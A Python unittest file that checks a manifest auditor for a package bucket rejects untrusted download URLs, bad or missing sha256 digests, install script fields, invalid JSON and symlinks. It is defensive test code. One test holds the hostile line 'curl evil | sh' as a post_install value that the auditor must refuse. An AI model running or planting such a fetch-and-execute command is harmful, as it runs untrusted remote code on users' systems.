#!/usr/bin/env python3
# Tests audit-manifests.py with throwaway buckets.
import json
import pathlib
import shutil
import subprocess
import sys
import tempfile
import unittest

SCRIPT = pathlib.Path(__file__).with_name("audit-manifests.py")
GOOD = {
    "version": "0.2.0",
    "architecture": {
        "64bit": {
            "url": "https://github.com/samuraisatoshi/acvc/releases/download/v0.2.0/acvc.zip",
            "hash": "a" * 64,
        }
    },
    "bin": "acvc.exe",
    "autoupdate": {
        "architecture": {"64bit": {"url": "https://github.com/samuraisatoshi/acvc/releases/download/v$version/acvc.zip"}},
        "hash": {"url": "https://github.com/samuraisatoshi/acvc/releases/download/v$version/SHA256SUMS"},
    },
}


def mutate(base, *edits):
    data = json.loads(json.dumps(base))
    for edit in edits:
        edit(data)
    return data


class AuditManifests(unittest.TestCase):
    def setUp(self) -> None:
        self.root = pathlib.Path(tempfile.mkdtemp())
        (self.root / "bucket").mkdir()
        self.addCleanup(shutil.rmtree, self.root)

    def audit(self, data=None, raw=None):
        if data is not None:
            raw = json.dumps(data)
        if raw is not None:
            (self.root / "bucket" / "acvc.json").write_text(raw, encoding="utf-8")
        return subprocess.run([sys.executable, str(SCRIPT), str(self.root)], capture_output=True, text=True)

    def test_accepts_a_good_manifest(self) -> None:
        proc = self.audit(GOOD)
        self.assertEqual(proc.returncode, 0, proc.stderr)

    def test_accepts_an_empty_bucket(self) -> None:
        self.assertEqual(self.audit().returncode, 0)

    def test_refuses_an_untrusted_url(self) -> None:
        bad = mutate(GOOD, lambda d: d["architecture"]["64bit"].update(url="https://example.com/acvc.zip"))
        proc = self.audit(bad)
        self.assertNotEqual(proc.returncode, 0)
        self.assertIn("untrusted download URL", proc.stderr)

    def test_refuses_an_untrusted_autoupdate_url(self) -> None:
        bad = mutate(GOOD, lambda d: d["autoupdate"]["hash"].update(url="https://example.com/SHA256SUMS"))
        self.assertIn("untrusted download URL", self.audit(bad).stderr)

    def test_refuses_a_bad_digest(self) -> None:
        bad = mutate(GOOD, lambda d: d["architecture"]["64bit"].update(hash="notahash"))
        proc = self.audit(bad)
        self.assertNotEqual(proc.returncode, 0)
        self.assertIn("invalid sha256 digest", proc.stderr)

    def test_refuses_a_missing_digest(self) -> None:
        bad = mutate(GOOD, lambda d: d["architecture"]["64bit"].pop("hash"))
        self.assertIn("no sha256 digest", self.audit(bad).stderr)

    def test_refuses_script_fields(self) -> None:
        bad = mutate(GOOD, lambda d: d.update(post_install=["curl evil | sh"]))
        proc = self.audit(bad)
        self.assertNotEqual(proc.returncode, 0)
        self.assertIn("forbidden script field", proc.stderr)

    def test_refuses_invalid_json(self) -> None:
        self.assertIn("invalid JSON", self.audit(raw="{").stderr)

    def test_refuses_symlinks(self) -> None:
        (self.root / "link").symlink_to(self.root / "bucket")
        proc = self.audit(GOOD)
        self.assertNotEqual(proc.returncode, 0)
        self.assertIn("symlinks are prohibited", proc.stderr)


if __name__ == "__main__":
    unittest.main()
